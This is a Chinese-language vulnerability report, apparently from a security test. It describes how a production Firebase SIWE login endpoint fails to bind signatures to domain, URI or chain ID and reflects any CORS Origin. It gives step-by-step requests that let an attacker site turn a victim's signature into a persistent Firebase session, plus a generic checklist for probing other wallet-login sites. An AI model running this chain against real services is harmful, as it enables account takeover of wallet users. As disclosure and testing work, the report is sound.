# SIWE verifyMessage 未绑定 domain/uri/chainId + CORS 反射 → 跨站签名复用换取 Firebase 会话

## 0. 一句话结论

Firebase callable `verifyMessage` 只核 `signature` 与 `nonce`，**完全不比对 SIWE 消息里的 `domain` / `URI` / `Chain ID`**，
也不校验请求的 `Origin`；同时 `getNonce` / `verifyMessage` 对任意 `Origin` **逐字反射** `access-control-allow-origin`。

⇒ 任意站点的网页都能：用受害者地址匿名取 nonce → 让受害者在攻击者站点上签一条「domain=攻击者域」的 SIWE 消息 →
把这条消息跨源提交到目标的 **生产** callable → 得到受害者钱包对应的 Firebase `customToken` →
换出 1 小时有效的 `idToken` + `refreshToken`。

边界（必须写清楚，避免夸大）：签名与地址的绑定是**严格的**（换钱包签名、跨地址 nonce、重放全被拒），
所以这是「签名语义未绑定到站点 → 跨源签名复用」，**需要受害者签一次名**，不是无签名绕过。

## 1. 前置条件

1. 目标 Cloud Functions 区域/项目可从网上直连（本例 `us-central1-dex-screener-16543`）。
2. 受害者对一条 SIWE 消息做过一次 `personal_sign`（攻击者侧完全可控消息文本，例如伪装成「Sign in to …」）。
3. 零凭据：`getNonce` 匿名可取，无需 Firebase 账号 / Authorization / Cookie。
4. **直连**：`curl --noproxy '*'` 或 python `urllib` + `ProxyHandler({})`；走 mitm 代理会剥离或改写 `Origin`，直接假阴性。
5. Firebase Web API Key：从站点前端 bundle / Next.js 产物里 grep `AIza` 取（客户端公开值，不是秘密）。

## 2. 请求与判据（照抄能跑）

### 2.1 匿名取 nonce，同时判定 CORS

```http
POST /getNonce HTTP/1.1
Host: us-central1-<PROJECT>.cloudfunctions.net
Origin: https://attacker.example
Content-Type: application/json

{"data":{"publicAddress":"<EIP-55 校验和地址>"}}
```

阳性判据：`200` +
`access-control-allow-origin: https://attacker.example`（逐字等于请求 Origin，非 `*`）+
`{"result":{"success":true,"nonce":"<32hex>"}}`

> 注意：`getNonce` 用 POST + `Content-Type: application/json` 属预检请求，预检也必须放行该 Origin，
> 否则浏览器侧不可达。实测 OPTIONS 与 POST 均回显 ACAO。

### 2.2 构造 SIWE（EIP-4361）消息并签名

关键点：**domain 写攻击者域、URI 写攻击者域**，服务端照收。

```
attacker.example wants you to sign in with your Ethereum account:
0x<ADDRESS_EIP55>

Sign in to attacker.example.

URI: https://attacker.example
Version: 1
Chain ID: 1
Nonce: <2.1 取到的 nonce>
Issued At: 2026-11-18T02:30:00.000Z
```

签名：`personal_sign`（EIP-191，`encode_defunct(text=msg)`）→ 65 字节 `0x…`。

消息格式上的硬性要求：
- 地址必须是 **EIP-55 校验和**形式，全小写/全大写会在解析阶段直接 `HTTP 500`；
- `message` 必须与签名时逐字节一致（含空行、字段顺序、换行符）；
- 换行用 `\n`。

### 2.3 提交签名（核心一步）

```http
POST /verifyMessage HTTP/1.1
Host: us-central1-<PROJECT>.cloudfunctions.net
Origin: https://attacker.example          ← 与 domain 同域，但服务端并不比对
Content-Type: application/json

{"data":{"message":"<2.2 完整消息>","signature":"0x<65B>"}}
```

阳性判据：
```
HTTP 200
access-control-allow-origin: https://attacker.example
{"result":{"success":true,"authToken":"eyJhbGciOiJSUzI1NiIs…"}}
```
`authToken` 就是 Firebase **custom token**。

补充实测：把请求 `Origin` 改成 `https://dexscreener.com`（消息里 domain 仍是 `attacker.example`）同样 `success:true`，
⇒ Origin 与 domain 都没有任何白名单比对。

### 2.4 custom token → 真实会话

```http
POST https://identitytoolkit.googleapis.com/v1/accounts:signInWithCustomToken?key=<FIREBASE_WEB_API_KEY>
Content-Type: application/json

{"token":"<authToken>","returnSecureToken":true}
```

阳性判据：
```json
{"kind":"identitytoolkit#VerifyCustomTokenResponse",
 "idToken":"eyJ…","refreshToken":"AMf…","expiresIn":"3600","isNewUser":false}
```
解 `idToken` 的 payload：`sub=<受害者钱包对应 uid>`、`sign_in_provider=custom`。
`expiresIn=3600` 且带 `refreshToken` ⇒ 是持续可续期的真实会话，不是一次性空壳。

## 3. 阴性对照（区分「签名严格」与「站点语义缺失」）

| 变体 | 结果 | 含义 |
|---|---|---|
| 同消息换另一把钱包签名 | `200 {"result":{"success":false,"error":{"message":"Signature does not match address of the message."}}}` | 验签真实有效 |
| 同一 `message+signature` 重放 | `invalid nonce` | nonce 一次性消费 |
| 用 A 地址取 nonce、B 地址的消息提交 | `invalid nonce` | nonce 与地址绑定 |
| domain/URI 任意值、Chain ID 0 或 137 | 全部 `success:true` | **缺口在 domain/uri/chainId** |
| `Issued At` 过期 / `Not Before` 在未来 | siwe 结构错误 | 时间字段有效 |
| 地址非 EIP-55 | `HTTP 500` | 解析期即失败，非漏洞不成立 |

⇒ 结论口径：**不是「跳过验签」，而是「验签通过但签名没有被绑定到站点」**。

## 4. 浏览器侧利用形态（为什么 CORS 是必要条件）

1. 攻击者页面 `https://attacker.example` 加载受害者钱包（injected provider / WalletConnect）。
2. 先用受害者地址 `fetch` 目标 `getNonce`（跨源，ACAO 回显 ⇒ 能读 nonce）。
3. 弹出签名请求，文案写成「Sign in to attacker.example」，domain 字段就是攻击者域——用户看不出异常。
4. 同一页面 `fetch` `verifyMessage`（跨源，ACAO 回显 ⇒ 能读 `authToken`）。
5. 用公开 Web API Key 调 `accounts:signInWithCustomToken`（identitytoolkit 本身允许任意 Origin 调）→ 拿到 `idToken`，
   可写进 localStorage / 直接拿去调目标后端。

注意：`getNonce`/`verifyMessage` 未带 `Access-Control-Allow-Credentials: true`，但本链路**不需要携带 Cookie**，
所以 ACAO 反射本身已足够；危害来自「返回值可被任意跨源脚本读取」。

## 5. 跨目标复用判据（任何 SIWE / 钱包登录站点）

1. 找 callable/REST：路径里出现 `getNonce|nonce|challenge`、`verifyMessage|verify|login`、`siwe`。
2. 取 nonce 时带一个**外域** Origin：看 ACAO 是否逐字回显（不是 `*`，也不是缺头）。
3. 构造 domain/URI 都写外域、Chain ID 写错（0/137）的消息，用自己钱包签一次提交：
   `success:true` + 返回 token ⇒ **domain/uri/chainId 未绑定**。
4. 若返回 token 是 Firebase custom token（JWT，`alg=RS256`，payload 无 `sub` 业务字段），
   立刻用项目 Web API Key 走 `accounts:signInWithCustomToken` 验证是否可直接换 ID token。
5. 同时必须做第 3 节的阴性对照，否则无法区分「站点语义缺失」与「验签被绕过」（后者严重度高得多，报告口径完全不同）。

## 6. 失败时的常见原因

1. **Origin 未加到请求**（curl/requests 默认不发）→ 看到的响应不带 ACAO，误判为不复现。
2. **走代理** → Origin 被剥离、响应体被替换，全假阴性。一律先 `--noproxy '*'`。
3. **地址未做 EIP-55** → `HTTP 500`（不是拒绝）。
4. **message 与签名原文不一致**（多一个空格/少一行空行/字段顺序不同）→ `Signature does not match`。
5. **nonce 过期或已被消费** → `invalid nonce`；重新取一次。
6. **API Key 用了别的项目** → `API_KEY_INVALID`；必须匹配 `us-central1-<project>` 同一个项目。
7. **拿 custom token 直接当 ID token 用** → 后端一律 401；必须走 `signInWithCustomToken` 兑换。

## 7. 取证与来源

- task#15 / `finding_id=85`（`finding_checks.verdict=verified`、`findings.status=confirmed`）。
- 2026-11-18 02:1x–02:4x UTC，本机 Linux python3 **无代理**直连；脚本 `poc.py`、输出 `poc_output.txt`、
  domain/uri/chainId 矩阵与 replay/nonce 对照脚本 `t19`/`t21`/`t23`/`t25`。
- 只做了只读验证：取 nonce、提交自己钱包的签名、兑换 token 后解码 payload 确认 `sub`/`sign_in_provider`，
  未调用任何业务写接口、未修改他人数据。